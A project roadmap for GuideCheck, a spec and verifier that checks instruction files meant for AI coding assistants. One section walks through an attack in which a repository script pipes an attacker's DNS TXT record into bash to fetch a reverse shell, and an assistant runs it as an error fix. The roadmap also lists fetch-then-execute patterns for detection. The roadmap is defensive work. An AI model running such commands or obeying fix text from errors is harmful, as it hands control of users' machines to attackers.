# Roadmap

Status: planning notes for actions not yet executed and decisions not yet made.

This roadmap is not normative. It records likely future work so unresolved
items are visible without being treated as commitments.

## Current work queue (reconciled 2026-12-27)

Current evidence and handoff disposition are recorded in the
[maintenance receipt](docs/maintenance-evidence-2026-10-03.md) and
[security maintenance record](docs/security/maintenance.md). Completed
foundations are not implementation tasks to repeat.

- Level 3 restricted command grammar build, state on 2026-11-24. On `main`
  (`e8bf9a9`, PR 18), unreleased: the draft profile text in `profiles/3.0.0/`,
  draft schemas in `schemas/3.0.0/`, the report invariants, the full evaluator
  in `scripts/guidecheck_restricted.py`, a 22-entry shape registry and a
  137-case fixture suite. `INTENT.md` records Sam's 2026-11-22 and 2026-11-24
  decisions. The local reference CLI evaluates a guide that declares 3.0.0 and
  labels the result a draft; the dispatcher refuses 3.0.0 for every other
  caller, and the hosted verifier keeps refusing it until a release decision.
  Remaining build work, none scheduled: rewrite `verifier-conformance.md`
  section 29 against `fixtures/profiles/3.0.0/` (it still lists 2.0.0 fixture
  names); a second independent conformance pass on the evaluator after
  `7af113f`; prose scans (advisory, warnings only), only if Sam wants them;
  repository-reading mode, so pins stop being reported only as declared. Not
  started and out of scope until Sam asks: release of 3.0.0 and migration of
  any guide, including the self-guide.
- Owner directions selected 2026-11-11 (see `INTENT.md`, Format over tool) set
  the order of work: a security containment tranche first; then the Level 3
  restricted command grammar as an opt-in profile, fixtures before code; then
  promotion planning. Scanner reduction to a character check shipped in
  3.0.0. Level 4 as a signed-artifact requirement is a selected direction with
  no implementation scheduled. A second local audit dated 2026-11-11 exists and is
  untracked like the first. The containment tranche, SEC-015, was pushed and
  deployed on 2026-11-12 (`1377fcc`): the hosted verifier stops awarding
  Level 4 and reports declared anchors as unverified (see the security
  maintenance record). SEC-003 has since closed (2026-12-04). This entry was added without
  re-reconciling the rest of the queue below.
- SEC-002 redirect-body containment was committed, pushed and verified live as
  `96c648e` on 2026-11-08, with regression coverage and an explicit transport-source
  digest expectation. SEC-003 absolute-deadline enforcement followed separately and closed on 2026-12-04; the security maintenance
  record owns the remaining findings and dated delivery evidence. The original
  audit stays local and untracked.
- Sponsors setup: SPONSORS.md and .github/FUNDING.yml landed on 2026-11-24
  (`a632505`).
- SEC-003 closed 2026-12-04: hosted fetches run in the supervised worker under
  a shared 20-second deadline. See [maintenance](docs/security/maintenance.md).
  Possible follow-up: report `dns-failed` accurately on the function runtime.
- The 2026-10-26 audit queue, SEC-001 to SEC-014, closed on 2026-12-04 and
  ships as release 2.1.0 (SEC-005, SEC-006 and SEC-013 closed for profile
  2.0.0; legacy and 1.0.0 stay frozen). The later 2026-11-11 and 2026-11-22
  local audits were re-triaged on 2026-12-04 and 2026-12-27; findings fixed
  since 2.1.0 ship as release 3.0.0 and are listed in the security maintenance
  record and in the changelog. The README trial
  is pinned to the `v2.1.0` tag (evidence recaptured 2026-12-04).
- DNS parser policy remains a bounded compatibility decision behind the
  security-maintenance queue. The
  [110-case diagnostic](docs/dns-anchor-parsing-2026-10-03.md) reproduces
  malformed-field acceptance and order-dependent conflicts across all supported
  profiles. Prefer an explicitly selected correction; do not change frozen
  legacy, 1.0.0 or 2.0.0 results without a separate compatibility decision.
- Standards-integration documentation is reconciled around inspectable
  installation. The [OWASP crosswalk](docs/owasp-crosswalk.md) and
  [ACS integration note](docs/acs-integration.md) pin the upstream schemas,
  method names and conditional AgBOM mappings. No adapter, runtime certification,
  external contribution or acceptance is established by those documents.
  A possible owner-selected public step is an ACS Discussion about instruction
  vetting at skill registration/load or knowledge retrieval, citing the crosswalk.
  No new outreach is selected; exploit-demonstration promotion remains excluded
  by the prior owner decision.
- LLM Top 10 2026 identifiers remain unmapped. The official linked download
  returned a No Access HTML page on October 3; obtain the official edition or
  a provenance-bearing supplied copy before mapping it. Do not substitute 2025
  identifiers or infer edition from workstream names. This is the remaining
  source-access item from the processed September 22 queue (see the
  [maintenance receipt](docs/maintenance-evidence-2026-10-03.md)).
- Signing/OpenSSF/citations: the in-repo pieces landed on 2026-10-21. Commits
  verify locally against `.github/allowed_signers` (SSH signing from 3ceb30a,
  2026-09-05, onward; earlier history is unsigned and GitHub web-flow merges use
  GitHub's key). `CITATION.cff`, a CodeQL gate, and a Scorecard workflow with
  `publish_results: false` exist, and Actions are pinned by commit SHA. Since
  then `.github/dependabot.yml` has Dependabot propose weekly updates to those
  pins. Still open as owner decisions: reviewing the first Scorecard and CodeQL
  results, publishing Scorecard results and a badge, release build-provenance
  attestations, and a DOI. Nothing here authorizes account changes or
  publication.
- Hosted execution-artifact verification and transitive scanning remain pending
  fetch-limit and budget design. A declared execution pin remains unverified.
  Exemption-list maintenance and mixed built/pulled Compose services remain
  design questions; class-warning promotion is a separate conformance decision.
- Second verifier, Level 5 fixtures/evaluator, higher provenance tiers and
  approval receipts remain demand/readiness-gated. Resolve receipt identity
  only after Level 5 fixture design. ACS documentation does not satisfy that gate.
- Other maintenance candidates: signed security.txt fetching, TLS/header replay
  and real HTTPS integration tests, browser report smoke tests, metadata
  parser-confusion coverage, size-boundary fuzzing, and full-schema coverage
  assessment. Dependency-free schema-backed checks already run in CI.
- Harnessie follow-up: assess compact local Level 4-ready presentation separately
  from anchor independence. Existing wrapped-verification, eval-prose, Pages,
  immutable-URL ordering and rotation guidance already shipped.
- Release 3.0.0 blocks older profiles by default, so guides that declare one,
  including this repository's own 0.7.1 guide, need a migration to 2.0.0 to pass
  without naming a version. Each migration changes guide bytes, manifest and
  anchors and is done on its own.
- Local exit status for guides that claim Level 4 is an open compatibility
  question. Under the 1.0.0 and 2.0.0 policies, a guide that declares
  `manifest-url` gets blocking `anchor.independent.missing` in local-file mode
  and exits 1 even at achieved Level 3, so no 2.0.0 fixture is a local exit-0
  example. `profiles/2.0.0/verifier-conformance.md` says local mode MAY skip
  cross-channel anchor checks. Any change needs an explicitly selected
  correction that leaves frozen 1.0.0 and 2.0.0 results intact. Evidence:
  [README trial evidence](docs/readme-trial-evidence-2026-10-21.md).
- The README now leads with a captured failed verification and a source-checkout
  trial (2026-10-21). The landing page hero now leads with the same captured
  failure, and the site Verify section and `docs/llms.txt` link the trial and
  the scanner route. Page title and social descriptions still carry the
  trust-boundary summary.

Completed and freshly reconciled:

- Software/profile 2.0.0 and the experimental POSIX JSON CLI are released. The
  [delivery procedure](docs/release-2.0.0.md) remains a procedure, while the
  maintenance receipt records the current release/CI/production observations.
  Broader CLI adoption is separate.
- AIDR-0001 version-aware anchor policy and local bounded-execution enforcement
  shipped in 1.0.0. Historical validation in
  [anchor-dispatch-validation.md](docs/anchor-dispatch-validation.md) retains its
  original scope; legacy reports and self-guide bytes remain frozen.
- Self-guide DNS now matches the unchanged guide and manifests. The hosted
  self-guide report reached Level 4 on October 3. The security.txt metadata
  repair is on remote main and matches live bytes. No DNS mutation is pending.
- Package license metadata now declares MIT for the reference code. Public
  claim wording, Homebrew instructions and the initial OWASP crosswalk are
  already on main. Companion-doc refinements from the 2026-10-03 tranche are on
  main (34331b9).
- Scanner and Python CLI packaging, self-guide manifests, DNS/repository-file
  anchor support, immutable release references, contract checks and Sigstore
  release/conformance-kit signing exist. Older milestone descriptions below
  are historical where marked as shipped.

## Resolved in the 0.1.0 review

A round of open-question resolution on 2026-05-21 settled the decisions below.
Normative outcomes are already in `spec.md` and `verifier-conformance.md`; the
implementation-detail outcomes are pinned here as specs to build against.

- Verifier CLI: the reference verifier is invoked as `guidecheck-verify`, with
  `--json` (default), `--pretty`, and `--level N` flags; exit code 0 on pass,
  1 on conformance failure or a result below the asserted level, 2 on usage or
  IO error.
- Verifier input object: a single `input` object with a `mode` discriminator
  (`file` or `url`) and mode-appropriate fields; no separate object variants.
- Verifier thresholds: approval-count warning at 10; non-URL metadata value
  warning over 80 bytes; fetch caps and timeouts per `verifier-conformance.md`
  section 9. No fixed `last-reviewed` expiry; staleness keys off the
  publisher's `valid-until` only, and `last-reviewed` age is reported as info.
- `repository-url` is the source repository root, a single field, not a
  project page (`spec.md` section 11).
- Root and well-known guide copies, when both are served, must be
  byte-identical (`spec.md` section 6).
- `code-executing` actions require approval at Level 3 (`spec.md` section 12,
  `verifier-conformance.md` section 18).
- `networked` actions stay SHOULD-approval at Level 3 and MUST at Level 5; no
  change.
- The Level 4 anchor wire formats in `spec.md` section 11 are ratified as the
  0.2.0 normative set.
- The cross-channel anchors stay equal; signed `security.txt` is not promoted
  above the others.
- A public append-only transparency log is recognized as an independent
  cross-channel anchor (`spec.md` section 11).
- finding ids remain fixture-contract identifiers for the 0.2.0 release and
  become normative once the fixture corpus is complete.
- Generated evals are acceptable as a regression harness for the 0.2.0 release;
  a verifier conformance claim requires static fixtures, which 0.2.0 does not
  yet make.
- Hosted verifier UX stays implementation guidance; the compact report and the
  output schema are the only contract.

## Future profile directions

Candidates for 0.3.0 and later. Not commitments.

- A second independent verifier implementation in Go or Rust, ported from the
  Python reference and human-verified divergence by divergence. Targeted as
  the first reactivation move per the 2026-06-09 disposition note, not as
  active 0.6.x work. Language choice (Go vs Rust) deferred until reactivation;
  Go is the working preference for a parser/checker with simpler dependency
  graph, Rust offers stronger correctness primitives. Until then the
  conformance kit plus SHA256SUMS plus Sigstore signatures stand as the
  cross-implementation contract.

- A higher provenance tier above Level 5 requiring a code signature and a
  transparency-log entry. The conformance ladder stays 0 to 5 for now;
  provenance hardening would land within the existing tiers, not as a numbered
  Level 6.
- An optional signed verifier-report envelope for hosted checkers, CI, and
  assistant-runtime consumption.
- A future Level 5 runtime conformance profile. Detailed sequencing lives in
  `docs/level-5-implementation-plan.md`; roadmap entries here stay at the
  milestone level.
- A requirement that Level 5 runtimes publish an attestation or conformance
  report.
- A self-verification report published by hosted verifiers.
- Draft Level 5 planning lives in `docs/level-5-runtime-conformance.md` and
  `docs/level-5-implementation-plan.md`. Keep these as non-normative design
  notes until the Level 1-4 fixture and validation base is stronger.
- A canonical approval-record encoding and digest, so a Level 5 approval is a
  recomputable receipt rather than a required field set. See "Canonical
  approval receipt (2026-07-31)" below.
- Fixture-suite release signing shipped in 0.6.0 using Sigstore.

## Runtime-indirection threat class (2026-07-02)

Prompted by the 0din write-up "Clone This Repo and I Own Your Machine"
(https://0din.ai/blog/clone-this-repo-and-i-own-your-machine). That attack ships
a benign-looking `scripts/setup.sh` that runs `dig +short TXT _cfg.<attacker> |
bash`, fetching a base64 reverse-shell payload from an attacker-controlled DNS TXT
record; an assistant auto-runs the documented fix on error recovery. No malicious
bytes live in the repository and nothing is hidden in the text: the payload
materializes at runtime over DNS.

This is the same trust-boundary failure GuideCheck already names (the reviewed
surface should equal the executed surface), reached through runtime indirection and
transitive script invocation rather than presentation-layer hidden text. It is
inside the profile's thesis and only partly inside its current enforcement. Level 4
provenance is irrelevant here: an attacker who owns the repository can anchor a
byte-perfect Level 4 guide (`spec.md` section 27).

Already covered by the profile, verified 2026-07-02:

- `code-executing` actions (including `bash setup.sh`, `python -m pkg`) MUST require
  approval at Level 3 (`spec.md` section 12); a correctly declared block that omits
  approval is a blocking `approval.required-missing`.
- the prohibition on "decode, deobfuscate, or execute encoded content from any
  source" (`spec.md` section 15) names the base64-then-execute primitive.
- the integrity-versus-instruction fetch distinction (`spec.md` section 15) already
  separates the legitimate `_assistant-guide.<domain>` TXT anchor from a
  payload-bearing TXT fetch.
- a visible `curl URL | sh`, and now `dig TXT | bash` (see below), is a blocking
  `command.fetch-execute`.

Landed 2026-07-02 (reference verifier, additive detection, existing finding ids, no
profile version change):

- DNS clients (`dig`, `nslookup`, `host`, `drill`, `kdig`) added to the network-tool
  set, and bash `/dev/tcp` and `/dev/udp` pseudo-devices modeled as network access,
  in `scripts/guidecheck_verify.py`. A DNS TXT lookup piped into an interpreter now
  raises the same blocking `command.fetch-execute` as `curl | sh`; a bare DNS lookup
  or a `/dev/tcp` socket raises `network.command-implies-networked`. Regression
  coverage in `scripts/test_parser_edge_cases.py` and fixture
  `fixtures/invalid/command-dns-fetch-execute-as-normal`. Recorded in
  `threat-register.md`.
- Transitive-execution detection groundwork (the C2 gaps from the 0.7.0 proposal):
  `scripts/guidecheck_verify.py` now classifies a bare path-qualified executable
  (`./scripts/setup.sh`, `/opt/x/run`), an interpreter with a path argument
  (`sh ./install`), and container builds or runs
  (`docker`/`podman`/`buildah`/`nerdctl`) as `code-executing`, so under-declaring
  them as `class: normal` now raises `action-block.class.code-executing-missing`
  and `approval.command-implies-required` instead of nothing. Read-only container
  queries and data tools are guarded against false positives. Additive detection
  reusing existing warning ids; it is the substrate the 0.7.0 `action.exec-unbounded`
  rule keys off, not that rule itself. Regression coverage in
  `scripts/test_parser_edge_cases.py` and fixture
  `fixtures/invalid/command-local-script-under-declared`. Recorded in
  `threat-register.md`; the normative rule landed in `spec.md` section 12 in
  the 0.7.0 cycle.

Landed in 0.7.0 (spec plus docs, 2026-07-02): the bounded-execution rule below is
now normative in `spec.md` section 12 ("Code-executing actions and the review
boundary"), with the bound-versus-exempt axis, the `exec-sha256` and `exec-opaque`
action fields, the section 13 stop-and-ask item, the section 15 reinforcement, and
five finding ids in `finding-ids.md` and `verifier-conformance.md`. The profile is
bumped to 0.7.0 across all surfaces. Reference-verifier and hosted-verifier
enforcement of `action.exec-unbounded`, `exec-sha256` verification, and
transitive-closure scanning is the work originally deferred to a 0.7.x
release and sequenced in `docs/0.7-verifier-enforcement-plan.md`. Local script
enforcement shipped in 1.0.0 (commit 3ceb30a) and is carried in 2.0.0; hosted
artifact reads remain pending. Current self-guide DNS evidence is linked from the work queue above. The bound-versus-exempt axis and the adversarial hardening behind
it are summarized in the covered/landed/candidate notes in this section and in
`threat-register.md`.

Historical 0.7.0 design rationale (the bound rule and stop-and-ask text shipped;
remaining enforcement is tracked in the current queue):

- Bound the transitive execution surface. A `code-executing` action that invokes a
  local script or entry point (`bash scripts/setup.sh`, `python -m pkg`, `make
  target`, `npm run x`) points at logic outside the reviewed 8 KiB artifact, so "one
  bounded artifact" does not hold transitively. Options: require the effective
  commands to be inlined as their own action blocks, require an `exec-sha256` field
  pinning the invoked bytes, or emit an explicit opaque-code-target finding so the
  human knows the guide is not self-contained at that action. This is the single most
  important structural gap the 0din class exposes, and it cannot be a verifier-only
  patch: the verifier has no script contents at review time.
- Add a stop-and-ask condition for acting on remediation text emitted by a failing
  command, tool, or error message (`spec.md` section 13). This names the exact 0din
  trigger: an assistant auto-running the fix printed by a RuntimeError. Any new
  finding id born from this work (for example a command-driven undeclared-egress
  error, or an unhashed-invoked-script error) must land with the spec text that
  defines it, not as a verifier-only addition.
- A Level 5 runtime requirement to surface the contents of an invoked script, and to
  treat any network or DNS fetch inside it as a `networked` sub-action under the
  declared `egress`, before approving a `code-executing` action. Durable defense;
  consistent with existing egress-enforcement language (`spec.md` section 12).

The instruction-surface scanner (see Adoption and distribution work, step 1)
checks characters and by design vacuously passes a
repository with no hidden text, so it would not by itself flag the 0din repository.
A separate tool could cover the runtime-primitive dimension: scan the scripts that documented
setup commands invoke for fetch-then-execute shapes (pipe-to-interpreter, `base64 -d
| sh`, `/dev/tcp`, DNS or web fetch into exec). The scanner stays a discovery front
door, not a conformance gate.

## Canonical approval receipt (2026-07-31)

Prompted by an external question: does GuideCheck define a stable digest or
receipt binding an approval to the exact action that executes, including
parameters, target, requesting identity, policy version, and expiry?

What exists today covers most of that binding, but not as a recomputable
artifact:

- `guide-sha256` binds the reviewed bytes, cross-published on an independent
  control plane (`spec.md` section 11).
- `exec-sha256` binds the bytes of an invoked in-repo artifact (`spec.md`
  section 12).
- The Level 5 session approval ledger binds guide URL, guide hash, verifier
  name, verifier version, achieved level, and action id, with verbatim display,
  no batching across action ids, and a stop on byte mismatch (`spec.md` section
  18).
- Parameters and target are bound structurally rather than by digest: one
  literal command, no chaining or substitution, declared `cwd`, `env`, and
  narrow `egress` (`spec.md` section 12).
- Expiry is session invalidation (guide hash change, verifier result change,
  explicit close, restart, declared idle timeout), not an approval TTL.

Two gaps are real:

- The ledger is a required field set, not a canonical serialization. There is
  no defined byte encoding, so no stable digest an independent auditor can
  recompute and no record that can be signed or carried across a trust
  boundary. Two conformant runtimes produce non-comparable receipts.
- Requesting identity is undefined. Nothing in the profile names which agent,
  session, or delegated principal requested the action.

Candidate work, not a commitment:

- Define a canonical approval-record encoding (field order, normalization,
  ASCII profile consistent with section 8) and a digest over it, so Level 5
  evidence becomes execution provenance rather than a log format. Level 4 is
  guide provenance; this is the missing counterpart.
- Decide whether requesting identity is a field inside the record or the signer
  over it. These are different trust models: a field is publisher-asserted
  metadata a verifier cannot check, a signature makes identity the thing that
  authenticates the record. This is the fork to resolve first, because the
  encoding depends on the answer.
- Reconcile with the optional signed verifier-report envelope already listed
  under Future profile directions. A receipt digest that does not cover the
  verifier output leaves the approval bound to a verdict that cannot be
  re-derived.
- Sequence after the Level 5 fixture-suite design, not before it. A receipt
  format with no conformance tests is a schema, not a guarantee.

## Near-term actions

- The reference verifier CLI covers Level 1 through Level 3 in local-file mode;
  it checks supplied sidecar manifest and independent-anchor evidence for
  consistency but caps at Level 3 (reporting `level4.requires-fetch`), since
  Level 4 requires fetched provenance. The hosted public-web verifier covers
  Level 1 through Level 3. It fetches declared package-registry metadata, DNS
  TXT records resolved over DNS-over-HTTPS, and repository-file evidence served
  by github.com, and reports them as unverified; it does not award Level 4. Strict
  profiles do not qualify repository evidence without established independence.
  Declared transparency logs are not fetched or qualified; they produce
  `anchor.transparency-log.unverified` pending a supported adapter.
  The hosted verifier is live as a preview at https://guidecheck.org/verify;
  do not present it as fully conformant, and do not claim Level 5 conformance,
  until the supporting runtime fixture suites are complete.
- Expand the repository-file anchor allowlist beyond github.com to gitlab.com,
  codeberg.org, bitbucket.org, and git.sr.ht in a future minor release; the
  0.6.0 cycle keeps it scoped to a single host while the channel beds in.
- Self-hosted Gitea, Forgejo, and GitLab instances cannot be allowlisted
  generically because each install lives on a different domain. A future
  per-instance opt-in (publisher declares `independent-repository-host` in the
  manifest, verifier honors it under stricter checks) is tracked as a
  candidate. No commitment.
- A future DNS TXT fetcher path that performs client-side DNSSEC validation
  with a vendored library, as an alternative to the current DoH-resolver
  reliance on the resolver's `AD` bit. No commitment.
- Self-guide DNS TXT anchor republish automation (evaluated 2026-07-02, not
  changing today; likely stays manual). The `_assistant-guide.guidecheck.org`
  TXT record is updated by hand at each release. The zone is on Namecheap
  BasicDNS (`registrar-servers.com`), whose API replaces the entire host set per
  call, so unattended automation there is awkward. Options considered:
  provider-API upsert (clean on Cloudflare, Route53, or deSEC; awkward on
  Namecheap), a Terraform-managed record, a semi-automation helper
  (`scripts/dns-anchor.py` / `make dns-anchor`) that computes the current guide
  hash and emits the exact TXT value plus a ready-to-run upsert command, and an
  approval-gated CI job with a DNS-scoped single-record token. The deciding
  factor is a trust trade-off: the DNS anchor is a Level 4 independent control
  plane precisely because DNS credentials are distinct from web-host and CI
  credentials (`threat-register.md`, provenance anchor risks). Putting a
  DNS-write token in the release pipeline that already builds and deploys the
  guide collapses that independence and weakens the cross-channel forge
  resistance the anchor exists to provide. Preferred direction if pursued: the
  semi-automation helper (removes the hash-copy error without giving CI a DNS
  key) with the human still performing the save, since the repository-file and
  manifest anchors already update automatically with the commit and keeping DNS
  in a separate human-gated trust domain is the more defensible posture. Full CI
  automation, if ever adopted, only behind a required-reviewer environment with
  an isolated token, and documented as an independence trade-off.
- Self-guide Level 4 manifest and independent DNS anchor are in place.
- Add a signed or otherwise independently anchored `security.txt` plan before
  claiming it as a Level 4 channel.
- Immutable release references are in place; do not reopen historical release work.
- Add signed verifier-report envelopes for hosted checker and CI consumption.
- Track repo-local blockers before executable Level 5 work in
  `docs/pre-level-5-readiness.md`.

## Adoption and distribution work

Sequenced adoption plan recorded 2026-07-01. Ordered: each step builds the
audience or the artifact the next step needs. Not commitments.

1. Shipped in 0.7.0: scan existing instruction surfaces. Extend the verifier/scanner to check
   artifacts people already publish (`AGENTS.md`, `CLAUDE.md`, README install
   sections, skill files, MCP tool descriptions) for hidden-instruction
   channels: HTML comments, invisible Unicode, CSS-hidden text, escape
   sequences. Since 3.0.0 it checks characters only (`INTENT.md`, Format over
   tool, direction 1). A scan must deliver value at zero ecosystem adoption of
   `assistant-guide.txt`; the profile is the remediation path, the scanner is
   the front door.
2. Python CLI packaging shipped; remaining presentation work: a one-command
   entry point from a package this project publishes, with ten seconds to
   first finding. Until then the supported paths are a source checkout
   (`uvx --from <checkout> guidecheck scan <url-or-file>`) and the Homebrew
   tap; GuideCheck is not published to npm or PyPI.
   The README now leads with a captured failed verification and a
   source-checkout trial (2026-10-21); no package-index entry point is
   published. Lead the site and README with the command and a short demo recording;
   reframe the top-line pitch from protocol language to "make sure your AI
   reads the same instructions you do." The spec moves one click deeper, not
   away.
3. Aggregate ecosystem scan. Use the scanner from step 1 against a defined
   corpus (for example, top 100 popular MCP servers or AI setup guides) and
   publish aggregate statistics plus positive callouts only. Responsible
   disclosure privately to any repository with a real finding; no named
   negative findings without consent. This is the white-hat salience test:
   measure engagement against prior spec-pitch posts.
4. Cut author cost to minutes. `guidecheck init` drafts an
   `assistant-guide.txt` from an existing README or INSTALL doc; a shields.io
   conformance badge ("GuideCheck L2") for adopter READMEs; a GitHub Action
   that verifies conformance in CI. The badge doubles as distribution on
   every adopting repository.
5. Borrowed distribution. Ride channels that already have audience: a Claude
   Code plugin or hook that checks for `assistant-guide.txt` (or scans the
   guide) before an agent follows setup instructions; MCP registries
   (official registry, Smithery, PulseMCP) treating conformance as a listing
   quality signal; an OWASP GenAI Security Project contribution citing
   GuideCheck as a prompt-injection mitigation for instruction surfaces
   (front-door route: open project meetings at
   https://genai.owasp.org/meetings/, OWASP Slack GenAI channels, and a
   GitHub issue or PR proposing GuideCheck for the AI Security Solutions
   Landscape); awesome-list entries for MCP and AI-security collections. The
   existing OWASP crosswalk and ACS integration note are candidate artifacts
   for an owner-selected public contribution. No contribution or new outreach
   is recorded by this plan.

Success measures per step: scanner installs and runs per week (1, 2), post
engagement relative to prior spec posts (3), badge count in the wild (4),
plugin installs and registry listings (5).

## Documentation work

- Extend the contents-with-anchor-links approach added to `spec.md` to
  `verifier-conformance.md` so both docs are navigable without depending on
  section numbers.
- Expand verifier author guidance with examples of compact reports and full
  machine-readable output.
- Maintain the non-normative [ACS integration note](docs/acs-integration.md)
  and [OWASP crosswalk](docs/owasp-crosswalk.md). The old AOS-note proposal is
  covered by these documents; an implementation and any external contribution
  remain separate decisions. Keep upstream revisions and evidence limits explicit.

The three integration notes below were added in the 0.3.x cycle and are
advisory perimeter documents, not core roadmap commitments. "Keep in sync"
means they track the normative documents; each may be restructured or
withdrawn without a profile version change.

- Keep the non-normative ACS integration note in `docs/acs-integration.md`
  describing how GuideCheck verifier output, action ids, approval gates,
  egress declarations, and stop conditions can feed Agent Control Standard
  runtime hooks, Guardian Agent verdicts, trace records, and AgBOM inventory.
  Keep ACS as a runtime-control integration surface, not a GuideCheck
  conformance dependency.
- Keep the non-normative MCP integration note in `docs/mcp-integration.md`
  describing where `assistant-guide.txt` can add value for MCP server
  installation guides, server manifests, tool permission review, resource
  exposure review, and MCP-host runtime enforcement. Keep the profile
  vendor-neutral and avoid making MCP a required transport or discovery
  mechanism.
- Keep the non-normative A2A integration note in `docs/a2a-integration.md`
  describing where GuideCheck can add value for Agent Card review,
  delegated-task instructions, remote-agent provenance, approval boundaries,
  and A2A task artifacts that instruct an assistant to act.
- Add an ecosystem relationship map showing how GuideCheck fits with
  Graceful Boundaries, Skill Provenance, Turnfile, Siteline, AI Posture, ACS,
  MCP, A2A, and AOS as delegated-agent trust infrastructure.
- Add a machine-onboarding page that summarizes GuideCheck's purpose,
  conformance limits, integration surfaces, and canonical docs for assistants
  and search systems without changing normative requirements.
- Add or refine a compact comparison of rendered review, raw-source review,
  and GuideCheck review integrity for public-facing education.
- Add a short threat-model primer for maintainers adding new finding ids.
- Expand the verifier examples page with full passing, failing, `not-found`,
  and warning-bearing JSON reports generated from current fixtures.

## Implementation work

- Maintain the local-file reference verifier CLI for Levels 1 through 3 and
  the hosted public-web verifier for Levels 1 through 3 on shared content
  checks. Neither awards Level 4. Do not extend either verifier to Level 5 runtime
  conformance until the supporting fixtures exist.
- Keep `scripts/eval_guidecheck.py` as a regression harness and reference map,
  not the verifier implementation.
- Continue separating the reference verifier from repository regression checks
  while preserving the same normalized fixture expectation contract.
- Emit machine-readable verifier output and the compact human-readable report
  from the same evidence model.
- Extend schema and fixture coverage as the local-file CLI contract evolves.
- Existing dependency-free schema checks validate the published contracts;
  assess remaining full JSON Schema coverage before selecting another tool.
- Add public-web replay fixtures through local HTTP servers for TLS edge cases
  and additional header variants.
- Replace modeled public-fetch scenarios with replayable public-web fixtures
  where practical, while keeping non-network deterministic tests as the default
  CI path.
- Add deterministic tests for the remaining cross-channel hash anchor types.
- Add tests for registry-url parsing across npm, PyPI, Cargo, and generic
  registry records.
- Treat runtime-policy mapping for tool calls, MCP tool invocations, and
  delegated A2A tasks as optional Level 5 enforced-surface design research.
  Do not make those surfaces core conformance dependencies without a future
  profile decision.
- Add example machine-readable event records for guide verification, action
  selection, approval prompts, approval results, command execution, egress
  checks, and stop-condition denials so AOS-compatible or other observability
  systems can consume GuideCheck evidence without treating the hosted verifier
  as a central oracle.

## Release readiness

- Public repository URL configured and documented.
- Default branch and remote publishing flow verified.
- Canonical site serves `/.well-known/assistant-guide.txt`.
- Canonical site serves schemas at `https://guidecheck.org/schemas/`.
- Canonical site serves or links machine-readable verifier output.
- Guide hash is published through at least one independent channel.
- `security.txt` expiration and contact ownership are reviewed.
- The changelog for the current profile version is complete.
- All static fixtures and generated evals pass in CI.
- Each release packages the fixture suite and schemas as a standalone
  conformance kit with a `SHA256SUMS` file, so independent verifier authors
  can target a pinned corpus. From 0.6.0 onward releases are signed with
  Sigstore cosign keyless from the tag-triggered release workflow at
  `.github/workflows/release.yml`, with verification identity locked to
  `https://github.com/snapsynapse/guidecheck/.github/workflows/release.yml@refs/tags/v*`
  and transparency-log entries in Rekor. The SHA256SUMS file remains the
  integrity reference for 0.5.0 and prior; 0.6.0+ ships `.sig` and `.crt`
  bundles alongside each artifact.
